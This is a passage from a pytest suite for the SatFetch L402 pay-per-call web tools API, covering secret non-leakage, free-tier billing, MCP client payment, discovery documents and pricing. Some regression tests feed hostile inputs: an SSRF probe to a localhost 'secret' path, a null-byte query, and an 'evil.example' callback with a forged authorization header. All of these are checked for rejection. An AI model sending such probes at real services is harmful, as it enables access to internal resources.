    assert "Authorization" not in dump and "L402 " not in dump
    assert TEST_PREIMAGE not in caplog.text
    assert TEST_SECRET not in caplog.text


def test_production_responses_database_and_logs_never_leak_secrets(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    settings = make_prod_settings(tmp_path)
    backend = FakeLightningBackend()
    app = make_app(settings, lightning_backend=backend, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with caplog.at_level(logging.DEBUG):
        with TestClient(app) as client:
            for path, payload in (
                ("/healthz", None),
                ("/llms.txt", None),
                ("/openapi.json", None),
                ("/.well-known/mcp.json", None),
                ("/.well-known/ai-plugin.json", None),
            ):
                response = client.get(path) if payload is None else client.post(path, json=payload)
                assert response.status_code == 200
                assert TEST_SECRET not in response.text
                assert TEST_PREIMAGE not in response.text

            dispute = client.post("/v1/clean-markdown", json={"url": "https://example.com/article"})
            assert dispute.status_code == 402
            challenge = dispute.json()
            assert TEST_SECRET not in dispute.text and TEST_PREIMAGE not in dispute.text
            assert "demo_preimage" not in challenge
            paid = client.post(
                "/v1/clean-markdown",
                json={"url": "https://example.com/article"},
                headers={"Authorization": f"L402 {challenge['macaroon']}:{TEST_PREIMAGE}"},
            )
            assert paid.status_code == 200
            assert TEST_PREIMAGE not in paid.text and TEST_SECRET not in paid.text

            topup = client.post("/v1/topup", json={"amount_sats": 100})
            assert topup.status_code == 402
            assert TEST_PREIMAGE not in topup.text and TEST_SECRET not in topup.text
            topup_challenge = topup.json()
            activated = client.post(
                "/v1/topup",
                json={"amount_sats": 100},
                headers={"Authorization": f"L402 {topup_challenge['macaroon']}:{TEST_PREIMAGE}"},
            )
            assert activated.status_code == 200
            assert activated.json()["balance_sats"] == 100
            assert TEST_PREIMAGE not in activated.text and TEST_SECRET not in activated.text
            assert "x-l402-balance-remaining" in activated.headers

    dump = db_dump(tmp_path)
    assert TEST_PREIMAGE not in dump
    assert TEST_SECRET not in dump
    assert "L402 " not in dump
    assert TEST_PREIMAGE not in caplog.text
    assert TEST_SECRET not in caplog.text
    # The production 402 uses the standard payment wording and no demo hints.
    assert "Pay the BOLT-11 invoice" in " ".join(challenge["instructions"])
    assert app.state.store.total_sats == 110


# ---------------------------------------------------------------------------
# MCP free-tier-first flow and new tools
# ---------------------------------------------------------------------------


async def test_mcp_client_uses_free_tier_first_then_pays_and_new_tools(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    app = make_app(settings, fetcher=RoutingFetcher(), auditor=FakeAuditor(), renderer=FakeRenderer())
    transport = httpx.ASGITransport(app=app)
    client = mcp_server.L402Client(base_url=PUBLIC_BASE, transport=transport, demo_preimage="", nwc_url="", max_price_sats=100)

    def unwrap(result: dict[str, Any]) -> dict[str, Any]:
        assert result["content_trust"] == "untrusted"
        assert result["content_trust_marker"] == "[UNTRUSTED EXTERNAL CONTENT]"
        assert "untrusted_content" in result
        return result["untrusted_content"]

    search = unwrap(await client.post_paid("/v1/web-search", {"query": "l402 protocol", "max_results": 3}))
    assert search["result_count"] == 3 and search["backend"] == "duckduckgo_html"
    rendered = unwrap(
        await client.post_paid(
            "/v1/render-extract", {"url": "https://example.com/app", "selectors": {"price": ".price"}}
        )
    )
    assert rendered["structured"] == {"price": "€19.99"}
    clean = unwrap(await client.post_paid("/v1/clean-markdown", {"url": "https://example.com/article"}))
    assert "# Grote kop" in clean["markdown"]
    metadata = unwrap(await client.post_paid("/v1/extract-metadata", {"url": "https://example.com/article"}))
    assert metadata["title"] == "Paginatitel - Voorbeeldsite"
    audit = unwrap(await client.post_paid("/v1/dns-ssl-audit", {"domain": "example.com"}))
    assert audit["score"] == 100
    # Render is always paid (35 sats); four light free calls are used so far.
    assert app.state.store.total_sats == 35
    assert app.state.store.free_quota("127.0.0.1").remaining == 1
    fifth = unwrap(await client.post_paid("/v1/web-search", {"query": "fifth free", "max_results": 1}))
    assert fifth["result_count"] == 1

    # Five light free calls used; render was paid at 35 sats.
    # httpx ASGITransport connects as 127.0.0.1.
    assert app.state.store.total_sats == 35
    assert app.state.store.payment_count == 1
    assert app.state.store.free_quota("127.0.0.1").remaining == 0

    # The next call gets HTTP 402 and the MCP client pays automatically with the demo preimage.
    paid_search = unwrap(await client.post_paid("/v1/web-search", {"query": "paid search", "max_results": 1}))
    assert paid_search["result_count"] == 1
    assert app.state.store.total_sats == 55
    assert app.state.store.payment_count == 2
    assert db_rows(tmp_path, "SELECT kind, endpoint, amount_sats FROM payments ORDER BY rowid") == [
        {"kind": "single", "endpoint": "/v1/render-extract", "amount_sats": 35},
        {"kind": "single", "endpoint": "/v1/web-search", "amount_sats": 20},
    ]
    assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM free_calls WHERE status = 'used'") == [{"n": 5}]


async def test_mcp_new_tools_surface_validation_errors_before_payment() -> None:
    from mcp.server.mcpserver.exceptions import ToolError

    with pytest.raises(ToolError) as exc_info:
        await mcp_server.web_search("x" * 201)
    assert "before any payment" in str(exc_info.value)
    assert "string_too_long" in str(exc_info.value)

    with pytest.raises(ToolError) as exc_info:
        await mcp_server.web_search("bad\x00query")
    assert "before any payment" in str(exc_info.value)

    with pytest.raises(ToolError) as exc_info:
        await mcp_server.render_extract("http://127.0.0.1/secret")
    assert "before any payment" in str(exc_info.value)
    assert "ssrf_blocked" in str(exc_info.value)

    with pytest.raises(ToolError) as exc_info:
        await mcp_server.render_extract("https://example.com/app", {"price": "div["})
    assert "before any payment" in str(exc_info.value)


# ---------------------------------------------------------------------------
# Documentation and metadata checks
# ---------------------------------------------------------------------------


def test_examples_are_valid_and_linked_from_readme() -> None:
    examples_dir = PROJECT_ROOT / "examples"
    script_path = examples_dir / "python_prepaid_agent.py"
    config_path = examples_dir / "claude_cursor_mcp.json"
    assert script_path.is_file()
    assert config_path.is_file()

    readme = (PROJECT_ROOT / "README.md").read_text(encoding="utf-8")
    assert "examples/python_prepaid_agent.py" in readme
    assert "examples/claude_cursor_mcp.json" in readme

    source = script_path.read_text(encoding="utf-8")
    compile(source, str(script_path), "exec")
    tree = ast.parse(source)
    allowed_roots = set(sys.stdlib_module_names) | {"__future__", "httpx"}
    for node in tree.body:
        if isinstance(node, ast.Import):
            for alias in node.names:
                assert alias.name.split(".")[0] in allowed_roots, alias.name
        elif isinstance(node, ast.ImportFrom) and node.module:
            assert not node.module.startswith("app"), node.module
            assert node.module.split(".")[0] in allowed_roots | {"l402_client"}, node.module
    # The example must not carry its own wallet/HTTP stack or follow redirects.
    assert "urllib.request" not in source
    assert "follow_redirects=False" in source
    assert "https" in source and "_validate_base_url" in source

    config = json.loads(config_path.read_text(encoding="utf-8"))
    server = config["mcpServers"]["l402-web-tools"]
    assert server["type"] == "stdio"
    assert "python" in server["command"]
    assert server["args"][-1].endswith("mcp_server.py")
    assert server["env"]["L402_API_BASE_URL"].startswith(("http://", "https://"))
    assert server["env"]["L402_MCP_MAX_PRICE_SATS"] == "100"


async def test_prepaid_agent_example_uses_free_tier_then_tops_up(tmp_path: Path) -> None:
    script_path = PROJECT_ROOT / "examples" / "python_prepaid_agent.py"
    spec = importlib.util.spec_from_file_location("python_prepaid_agent_example", script_path)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = module
    spec.loader.exec_module(module)

    settings = make_free_settings(tmp_path, free_calls_per_window=1, free_render_daily_limit=0)
    app = make_app(
        settings,
        lightning_backend=FakeLightningBackend(),
        fetcher=RoutingFetcher(),
        renderer=FakeRenderer(),
        auditor=FakeAuditor(),
    )

    class TestClientAsyncTransport(httpx.AsyncBaseTransport):
        def __init__(self, client: TestClient) -> None:
            self.client = client

        async def handle_async_request(self, request: httpx.Request) -> httpx.Response:
            body = await request.aread()
            response = self.client.request(
                request.method,
                request.url.path + (f"?{request.url.query.decode()}" if request.url.query else ""),
                content=body,
                headers=dict(request.headers),
            )
            return httpx.Response(response.status_code, headers=response.headers, content=response.content)

    with TestClient(app) as client:
        transport = TestClientAsyncTransport(client)
        # Explicitly reject plain HTTP base URLs and default to the 5,000-sat hero bundle.
        with pytest.raises(ValueError):
            module.L402Agent("http://testserver", transport=transport)
        async with module.L402Agent("https://testserver", transport=transport) as agent:
            assert agent.topup_sats == 5000
            assert agent.max_session_sats == 5000

            # First call uses the free tier; no top-up happens while free calls remain.
            search, search_billing = await agent.call("/v1/web-search", {"query": "l402", "max_results": 3})
            assert search_billing == "free tier (0 free calls left)"
            assert search["result_count"] >= 1
            assert agent.macaroon is None and agent.balance_sats is None

            # Second call gets HTTP 402, activates 5,000 sats of prepaid credit, and retries.
            rendered, render_billing = await agent.call(
                "/v1/render-extract",
                {"url": "https://example.com/", "selectors": {"title": "h1"}},
            )
            assert render_billing == "prepaid credit (35 sats, balance 5465 sats)"
            assert agent.macaroon is not None and agent.preimage is not None
            assert agent.balance_sats == 5465
            assert "title" in (rendered.get("structured") or {})

            # Later calls reuse the same prepaid macaroon and deduct the endpoint price.
            follow_up, follow_billing = await agent.call("/v1/web-search", {"query": "l402", "max_results": 2})
            assert follow_billing == "prepaid credit (20 sats, balance 5445 sats)"
            assert agent.balance_sats == 5445


def test_readme_is_english_and_lists_all_features(tmp_path: Path) -> None:
    readme = (PROJECT_ROOT / "README.md").read_text(encoding="utf-8")
    for needle in (
        "# SatFetch",
        "/v1/render-extract",
        "/v1/web-search",
        "35 sats",
        "20 sats",
        "EUR 15.00",
        "Free tier",
        "Fair billing",
        "SQLite",
        "WAL",
        "BEGIN IMMEDIATE",
        "Docker",
        "MCP",
        "security regression checks",
        "selectors",
        "X-L402-Balance-Remaining",
        "X-Free-Calls-Remaining",
        "X-Revenue-Milestone",
        "TRUST_PROXY_HEADERS",
        "sandbox",
    ):
        assert needle in readme, needle
    for dutch in ("Voorbeeld", "Abonnement", "Betaalverzoek", "Installatie", "Beveiliging", "Overzicht"):
        assert dutch not in readme, dutch


def test_discovery_and_error_messages_are_english(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), renderer=FakeRenderer())
    with TestClient(app) as client:
        llms = client.get("/llms.txt").text
        for needle in (
            "Recommended AI-agent workflow",
            "site-report",
            "WebSockets",
            "SSRF",
            "Fair billing",
            "Prepaid credit",
            "X-L402-Balance-Remaining",
        ):
            assert needle in llms, needle
        schema = client.get("/openapi.json").json()
        render_op = schema["paths"]["/v1/render-extract"]["post"]
        assert render_op["x-price-sats"] == 35
        assert "headless Chromium" in render_op["description"]
        assert render_op["summary"].startswith("Render & Extract (35 sats)")
        search_op = schema["paths"]["/v1/web-search"]["post"]
        assert search_op["x-price-sats"] == 20
        assert search_op["summary"].startswith("Web Search (20 sats)")
        assert schema["paths"]["/v1/topup"]["post"]["summary"].startswith("Prepaid credit top-up")
        for schema_name in ("RenderExtractRequest", "WebSearchRequest"):
            component = schema["components"]["schemas"][schema_name]
            assert component.get("additionalProperties") is False, schema_name
        good_search = {"query": "hello"}
        search_headers = auth_headers(request_challenge(client, "/v1/web-search", good_search))
        error = client.post("/v1/web-search", json={"query": "x" * 300}, headers=search_headers)
        assert error.status_code == 422
        assert error.json()["message"] == "Request validation failed."
        missing = client.get("/does-not-exist")
        assert missing.status_code == 404
        assert missing.json()["message"] == "Not Found"


# ---------------------------------------------------------------------------
# v1.1.1: version, official public URL, discovery endpoints and hardening
# ---------------------------------------------------------------------------


class ProviderFetcher(FakeFetcher):
    """FakeFetcher with a scripted JSON API client for search-provider tests."""

    def __init__(self, *, api_handler: Any = None, fetch_handler: Any = None, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.api_calls: list[dict[str, Any]] = []
        self._api_handler = api_handler
        self._fetch_handler = fetch_handler

    async def request_json(
        self,
        method: str,
        url: str,
        *,
        headers: dict[str, str] | None = None,
        payload: dict[str, Any] | None = None,
    ) -> RawResponse:
        self.api_calls.append(
            {"method": method, "url": url, "headers": dict(headers or {}), "payload": payload}
        )
        if self._api_handler is None:
            raise AssertionError("Unexpected provider API call")
        result = self._api_handler(method, url, headers or {}, payload)
        if isinstance(result, BaseException):
            raise result
        return result

    async def fetch(self, url: str, *, require_html: bool = True) -> FetchedPage:
        if self._fetch_handler is not None:
            self.calls.append({"url": url, "require_html": require_html})
            result = self._fetch_handler(url)
            if isinstance(result, BaseException):
                raise result
            return result
        return await super().fetch(url, require_html=require_html)


def _search_json(status: int, payload: Any) -> RawResponse:
    return RawResponse(
        status=status,
        headers={"content-type": "application/json"},
        body=json.dumps(payload).encode("utf-8"),
    )


def test_release_version_official_url_and_production_topology_are_documented() -> None:
    import app as app_package

    assert app_package.__version__ == "1.3.0"
    settings = Settings(_env_file=None, demo_mode=True)
    assert settings.api_version == "1.3.0"
    assert settings.public_base_url == "https://satsforge.tail55ceab.ts.net"
    root = PROJECT_ROOT
    server = json.loads((root / "server.json").read_text(encoding="utf-8"))
    assert server["version"] == "1.3.0"
    readme = (root / "README.md").read_text(encoding="utf-8")
    assert "https://satsforge.tail55ceab.ts.net" in readme
    assert "1.3.0" in readme and "version-1.3.0" in readme
    for stale in ("trycloudflare.com", "CLOUDFLARED_TUNNEL_TOKEN", "dakota-uncertainty"):
        assert stale not in readme, stale
    env_example = (root / ".env.example").read_text(encoding="utf-8")
    for needle in (
        "PUBLIC_BASE_URL=https://satsforge.tail55ceab.ts.net",
        "SEARCH_BACKEND=auto",
        "BRAVE_SEARCH_API_KEY=",
        "TAVILY_API_KEY=",
        "RENDER_MAX_SESSION_BYTES=15000000",
        "RENDER_MAX_CONCURRENCY=2",
        "RENDER_MAX_USES=25",
        "NWC_TIMEOUT_SECONDS=10",
        "L402_MCP_MAX_SESSION_SATS=500",
    ):
        assert needle in env_example, needle
    assert "CLOUDFLARED_TUNNEL_TOKEN" not in env_example
    compose = (root / "docker-compose.yml").read_text(encoding="utf-8")
    assert '127.0.0.1:8000:8000' in compose
    assert "0.0.0.0" not in compose
    assert "\n  cloudflared:" not in compose and "cloudflare/cloudflared" not in compose
    assert "CLOUDFLARED_TUNNEL_TOKEN" not in compose
    for needle in (
        "RENDER_MAX_SESSION_BYTES",
        "RENDER_MAX_CONCURRENCY",
        "RENDER_MAX_USES",
        "NWC_TIMEOUT_SECONDS",
        "BRAVE_SEARCH_API_KEY",
        "TAVILY_API_KEY",
        "SEARCH_BACKEND",
        "mem_limit: 768m",
        'TRUST_PROXY_HEADERS: "true"',
    ):
        assert needle in compose, needle
    mcp_example = json.loads((root / "examples" / "claude_cursor_mcp.json").read_text(encoding="utf-8"))
    assert (
        mcp_example["mcpServers"]["l402-web-tools"]["env"]["L402_API_BASE_URL"]
        == "https://satsforge.tail55ceab.ts.net"
    )
    agent_example = (root / "examples" / "python_prepaid_agent.py").read_text(encoding="utf-8")
    assert "https://satsforge.tail55ceab.ts.net" in agent_example
    assert mcp_server.DEFAULT_API_BASE_URL == "https://satsforge.tail55ceab.ts.net"


def test_v111_settings_validation(tmp_path: Path) -> None:
    for bad in (0.9, 60.1, 0.0, -1):
        with pytest.raises(ValidationError):
            make_settings(tmp_path, nwc_timeout_seconds=bad)
    assert make_settings(tmp_path, nwc_timeout_seconds=1.0).nwc_timeout_seconds == 1.0
    assert make_settings(tmp_path, nwc_timeout_seconds=60.0).nwc_timeout_seconds == 60.0
    with pytest.raises(ValidationError):
        make_settings(tmp_path, render_max_concurrency=0)
    with pytest.raises(ValidationError):
        make_settings(tmp_path, render_max_uses=0)
    with pytest.raises(ValidationError):
        make_settings(tmp_path, render_max_session_bytes=0)
    with pytest.raises(ValidationError):
        make_settings(tmp_path, search_backend="bing")
    for backend in ("auto", "duckduckgo_lite", "duckduckgo_html"):
        assert make_settings(tmp_path, search_backend=backend).search_backend == backend
    stripped = make_settings(
        tmp_path,
        brave_search_api_key=SecretStr("  brave-secret  "),
        tavily_api_key=SecretStr(" tv "),
    )
    assert stripped.brave_search_api_key.get_secret_value() == "brave-secret"
    assert stripped.tavily_api_key.get_secret_value() == "tv"


def test_head_root_has_same_headers_empty_body_and_discovery_is_free(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        get_response = client.get("/")
        head_response = client.head("/")
        assert get_response.status_code == 200 and head_response.status_code == 200
        assert head_response.content == b""
        assert head_response.headers["content-type"].startswith("application/json")
        for name in (
            "content-type",
            "content-length",
            "x-content-type-options",
            "x-frame-options",
            "referrer-policy",
            "permissions-policy",
        ):
            assert head_response.headers.get(name) == get_response.headers.get(name), name
        free_paths = [
            "/",
            "/robots.txt",
            "/.well-known/agent.json",
            "/.well-known/agent-card.json",
            "/pricing",
            "/api/pricing",
            "/v1/models",
            "/api/models",
            "/llms.txt",
            "/.well-known/mcp.json",
            "/.well-known/x402",
            "/.well-known/x402.json",
            "/.well-known/l402.json",
        ]
        for path in free_paths:
            response = client.get(path)
            assert response.status_code == 200, (path, response.status_code)
            assert "www-authenticate" not in response.headers
        assert db_rows(tmp_path, "SELECT * FROM free_calls") == []
        # A paid endpoint still has its full free allowance after all discovery traffic.
        paid = client.post("/v1/extract-metadata", json={"url": "https://example.com/article"})
        assert paid.status_code == 200, paid.text
        assert paid.headers["x-free-calls-remaining"] == "4"


def test_robots_txt_guides_ai_crawlers_to_discovery_documents(tmp_path: Path) -> None:
    app = make_app(make_settings(tmp_path), fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        response = client.get("/robots.txt")
    assert response.status_code == 200
    assert response.headers["content-type"].startswith("text/plain")
    assert "charset=utf-8" in response.headers["content-type"].lower()
    text = response.text
    assert "User-agent: *" in text
    for crawler in ("GPTBot", "ClaudeBot", "PerplexityBot", "Google-Extended", "Googlebot", "Bingbot"):
        assert f"User-agent: {crawler}" in text, crawler
    for allowed in ("/", "/docs", "/openapi.json", "/llms.txt", "/llms-full.txt", "/.well-known/*"):
        assert f"Allow: {allowed}" in text, allowed
    assert f"Sitemap: {PUBLIC_BASE}/sitemap.xml" in text
    assert response.headers["x-content-type-options"] == "nosniff"


def test_agent_card_and_alias_expose_complete_a2a_metadata(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        card = client.get("/.well-known/agent.json")
        alias = client.get("/.well-known/agent-card.json")
        index = client.get("/").json()
        llms = client.get("/llms.txt").text
        schema = client.get("/openapi.json").json()
    assert card.status_code == 200 and alias.status_code == 200
    assert card.json() == alias.json()
    data = card.json()
    assert card.headers["content-type"].startswith("application/json")
    assert data["name"] == "SatFetch L402 Web Tools API"
    assert data["version"] == "1.3.0"
    assert data["url"] == f"{PUBLIC_BASE}/a2a"
    assert data["provider"] == {
        "organization": "SatFetch Labs",
        "url": "https://github.com/satsforge-labs/satsforge-l402-api",
    }
    assert data["capabilities"] == {
        "streaming": False,
        "pushNotifications": False,
        "stateTransitionHistory": False,
    }
    assert data["defaultInputModes"] == ["application/json"]
    assert data["defaultOutputModes"] == ["application/json"]
    auth = data["authentication"]
    assert auth["free_tier"]["calls_per_window"] == 5
    assert auth["free_tier"]["window_seconds"] == 86_400
    assert auth["l402"]["challenge_status"] == 402
    assert auth["l402"]["single_use"] is True
    assert auth["l402"]["authorization_header"] == "Authorization: L402 <macaroon>:<preimage>"
    assert auth["prepaid"]["endpoint"] == f"{PUBLIC_BASE}/v1/topup"
    assert auth["prepaid"]["amounts_sats"] == [5000, 500, 100]
    assert auth["prepaid"]["multi_use"] is True
    expected_skills = {
        "render_extract": ("/v1/render-extract", 35),
        "dns_ssl_audit": ("/v1/dns-ssl-audit", 15),
        "pdf_to_markdown": ("/v1/pdf-to-markdown", 10),
        "site_report": ("/v1/site-report", 50),
        "screenshot_pdf": ("/v1/screenshot-pdf", 50),
        "webhook_box": ("/v1/webhook-box", 20),
        "clean_markdown": ("/v1/clean-markdown", 10),
        "extract_metadata": ("/v1/extract-metadata", 5),
        "web_search": ("/v1/web-search", 20),
        "fix_lookup": ("/v1/fix-lookup", 10),
        "agent_reputation": ("/v1/agent-reputation", 10),
        "vault_put": ("/v1/vault/put", 5),
        "pipeline": ("/v1/pipeline", 75),
        "watch": ("/v1/watch", 50),
        "batch_markdown": ("/v1/batch-markdown", 40),
        "report_share": ("/v1/report/share", 15),
        "structured_extract": ("/v1/structured-extract", 25),
        "semantic_diff": ("/v1/diff", 20),
        "diff_monitor": ("/v1/diff-monitor", 20),
        "llms_audit": ("/v1/llms-audit", 30),
        "attestation_diff": ("/v1/attestation/diff", 20),
        "fact_verify": ("/v1/fact-verify", 25),
        "llms_generate": ("/v1/llms-generate", 40),
        "site_map_extract": ("/v1/site-map-extract", 60),
        "price_watch": ("/v1/price-watch", 30),
        "workflow": ("/v1/workflow", 20),
        "table_extract": ("/v1/table-extract", 20),
    }
    skills = {skill["id"]: skill for skill in data["skills"]}
    assert set(skills) == set(expected_skills)
    for skill_id, (path, price) in expected_skills.items():
        skill = skills[skill_id]
        assert skill["endpoint"] == f"{PUBLIC_BASE}{path}"
        assert skill["method"] == "POST"
        assert skill["price_sats"] == price
        assert isinstance(skill["description"], str) and skill["description"]
        assert skill["inputSchema"]["type"] == "object"
        assert skill["examples"] and isinstance(skill["examples"][0], str)
        assert isinstance(skill["input_example"], dict)
        assert skill_id == "webhook_box" or skill["input_example"]
    assert index["discovery"]["agent_card"] == f"{PUBLIC_BASE}/.well-known/agent.json"
    assert f"{PUBLIC_BASE}/.well-known/agent.json" in llms
    assert f"{PUBLIC_BASE}/.well-known/agent-card.json" in llms
    assert "/.well-known/agent.json" in schema["paths"]
    assert "/.well-known/agent-card.json" in schema["paths"]
    assert "/robots.txt" in schema["paths"]
    assert "/pricing" in schema["paths"]
    assert "/v1/models" in schema["paths"]


def test_pricing_endpoints_share_rate_sheet_and_compute_eur(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    converter = SatsEurConverter(80_000.0, tickers=())
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), eur_converter=converter)
    with TestClient(app) as client:
        primary = client.get("/pricing")
        alias = client.get("/api/pricing")
    assert primary.status_code == 200 and alias.status_code == 200
    assert primary.json() == alias.json()
    data = primary.json()
    assert data["currency"] == "sat"
    assert data["btc_eur_rate"] == 80_000.0
    assert data["btc_eur_rate_source"] == "fallback"
    assert data["free_tier"]["calls_per_window"] == 5
    assert data["free_tier"]["window_seconds"] == 86_400
    endpoints = {item["path"]: item for item in data["endpoints"]}
    expected = {
        "/v1/clean-markdown": 10,
        "/v1/extract-metadata": 5,
        "/v1/render-extract": 35,
        "/v1/web-search": 20,
        "/v1/dns-ssl-audit": 15,
        "/v1/pdf-to-markdown": 10,
        "/v1/site-report": 50,
        "/v1/screenshot-pdf": 50,
        "/v1/webhook-box": 20,
        "/v1/fix-lookup": 10,
        "/v1/agent-reputation": 10,
        "/v1/vault/put": 5,
        "/v1/pipeline": 75,
        "/v1/watch": 50,
        "/v1/batch-markdown": 40,
        "/v1/report/share": 15,
        "/v1/structured-extract": 25,
        "/v1/diff": 20,
        "/v1/diff-monitor": 20,
        "/v1/llms-audit": 30,
        "/v1/attestation/diff": 20,
        "/v1/fact-verify": 25,
        "/v1/llms-generate": 40,
        "/v1/site-map-extract": 60,
        "/v1/price-watch": 30,
        "/v1/workflow": 20,
        "/v1/table-extract": 20,
    }
    assert set(endpoints) == set(expected)
    for path, price in expected.items():
        item = endpoints[path]
        assert item["price_sats"] == price
        assert item["estimated_eur"] == pytest.approx(price * 80_000.0 / 100_000_000.0)
        assert item["endpoint"] == f"{PUBLIC_BASE}{path}"
    topup = data["prepaid_topup"]
    assert topup["endpoint"] == f"{PUBLIC_BASE}/v1/topup"
    assert topup["amounts_sats"] == [5000, 500, 100]
    assert [tier["amount_sats"] for tier in topup["tiers"]] == [5000, 500, 100]
    for tier in topup["tiers"]:
        assert tier["estimated_eur"] == pytest.approx(tier["amount_sats"] * 80_000.0 / 100_000_000.0)


@pytest.mark.parametrize("path", PAYMENT_DISCOVERY_PATHS)
def test_payment_discovery_well_known_routes_return_http_402_metadata(tmp_path: Path, path: str) -> None:
    settings = make_free_settings(tmp_path)
    converter = SatsEurConverter(80_000.0, tickers=())
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), eur_converter=converter)
    with TestClient(app) as client:
        response = client.get(path)
        index = client.get("/").json()
        llms = client.get("/llms.txt").text
        robots = client.get("/robots.txt").text
        sitemap = client.get("/sitemap.xml").text
        schema = client.get("/openapi.json").json()

    assert response.status_code == 200, path
    assert response.headers["content-type"].startswith("application/json")
    for header, value in PAYMENT_DISCOVERY_SECURITY_HEADERS.items():
        assert response.headers[header] == value, (path, header)
    assert "www-authenticate" not in response.headers
    assert "x-free-calls-remaining" not in response.headers
    data = json.loads(response.text)
    _assert_payment_discovery_document(data, settings, rate=80_000.0, source="fallback")
    assert index["discovery"] == data["discovery"]
    for key in ("l402_discovery", "x402_discovery", "pricing"):
        assert key in index["discovery"]
    assert "Allow: /.well-known/*" in robots
    for candidate in PAYMENT_DISCOVERY_PATHS:
        assert f"{PUBLIC_BASE}{candidate}" in llms, candidate
        assert f"{PUBLIC_BASE}{candidate}" in sitemap, candidate
        assert candidate in schema["paths"]
    changelog = (PROJECT_ROOT / "CHANGELOG.md").read_text(encoding="utf-8")
    section = changelog.split("## [1.1.2]", 1)[1].split("## [1.1.1]", 1)[0]
    assert "/.well-known/x402" in section
    assert "/.well-known/l402.json" in section


def test_payment_discovery_aliases_return_identical_document(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        responses = [client.get(path) for path in PAYMENT_DISCOVERY_PATHS]
    assert all(response.status_code == 200 for response in responses)
    payloads = [response.json() for response in responses]
    assert payloads[0] == payloads[1] == payloads[2]


def test_payment_discovery_production_mode_and_cached_live_rate_across_routes(tmp_path: Path) -> None:
    settings = make_prod_settings(tmp_path, free_calls_per_window=5)
    converter = SatsEurConverter(
        75_000.0,
        tickers=(("kraken", "https://ticker.example.test/xbteur"),),
        cache_ttl_seconds=900,
    )
    fetches: list[tuple[str, str]] = []

    async def fake_fetch_one(name: str, url: str) -> float:
        fetches.append((name, url))
        return 81_234.0

    converter._fetch_one = fake_fetch_one  # type: ignore[method-assign]
    app = make_app(
        settings,
        lightning_backend=FakeLightningBackend(),
        fetcher=FakeFetcher(),
        auditor=FakeAuditor(),
        eur_converter=converter,
    )
    with TestClient(app) as client:
        responses = [client.get(path) for path in PAYMENT_DISCOVERY_PATHS]
        cached = client.get(PAYMENT_DISCOVERY_PATHS[-1])
    assert all(response.status_code == 200 for response in [*responses, cached])
    assert fetches == [("kraken", "https://ticker.example.test/xbteur")]
    payloads = [response.json() for response in [*responses, cached]]
    assert payloads[0] == payloads[1] == payloads[2] == payloads[3]
    assert settings.demo_mode is False
    _assert_payment_discovery_document(payloads[0], settings, rate=81_234.0, source="kraken")


def test_payment_discovery_routes_survive_free_tier_exhaustion_without_sqlite_mutation(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    payload = {"url": "https://example.com/article"}
    with TestClient(app) as client:
        for index in range(5):
            paid = client.post("/v1/extract-metadata", json=payload)
            assert paid.status_code == 200, paid.text
            assert paid.headers["x-free-calls-remaining"] == str(4 - index)
        other = {"url": "https://example.com/other"}
        exhausted = client.post("/v1/extract-metadata", json=other)
        assert exhausted.status_code == 402
        assert exhausted.json()["reason"] == "free_tier_exhausted"
        rows_before = db_rows(tmp_path, "SELECT * FROM free_calls ORDER BY 1")
        assert len(rows_before) == 5
        for path in PAYMENT_DISCOVERY_PATHS:
            response = client.get(path)
            assert response.status_code == 200
            assert "www-authenticate" not in response.headers
            assert "x-free-calls-remaining" not in response.headers
            assert response.headers["x-content-type-options"] == "nosniff"
        assert db_rows(tmp_path, "SELECT * FROM free_calls ORDER BY 1") == rows_before
        still_blocked = client.post("/v1/extract-metadata", json=other)
        assert still_blocked.status_code == 402
        assert still_blocked.json()["reason"] == "free_tier_exhausted"


def test_payment_discovery_routes_never_consume_free_tier_or_require_payment(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        for _ in range(4):
            for path in PAYMENT_DISCOVERY_PATHS:
                response = client.get(
                    path,
                    params={"authorization": "free", "callback": "https://evil.example"},
                    headers={"Authorization": "L402 not-a-real-token", "X-Forwarded-For": "203.0.113.7"},
                )
                assert response.status_code == 200
                assert response.json()["base_url"] == PUBLIC_BASE
                assert "www-authenticate" not in response.headers
                assert "x-l402-price-sats" not in response.headers
                for header in ("x-free-calls-remaining", "x-free-calls-limit", "x-free-calls-reset"):
                    assert header not in response.headers
                assert response.headers["x-content-type-options"] == "nosniff"
        for path in PAYMENT_DISCOVERY_PATHS:
            rejected = client.post(
                path,
                json={"url": "https://example.com/article"},
                headers={"Authorization": "L402 junk"},
            )
            assert rejected.status_code == 405
            assert "x-free-calls-remaining" not in rejected.headers
            assert rejected.headers["x-content-type-options"] == "nosniff"
        assert db_rows(tmp_path, "SELECT * FROM free_calls") == []
        paid = client.post("/v1/extract-metadata", json={"url": "https://example.com/article"})
        assert paid.status_code == 200, paid.text
        assert paid.headers["x-free-calls-remaining"] == "4"


def test_http_402_responses_include_canonical_discovery_links(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        paid = client.post("/v1/extract-metadata", json={"url": "https://example.com/article"})
        topup = client.post("/v1/topup", json={"amount_sats": 100})
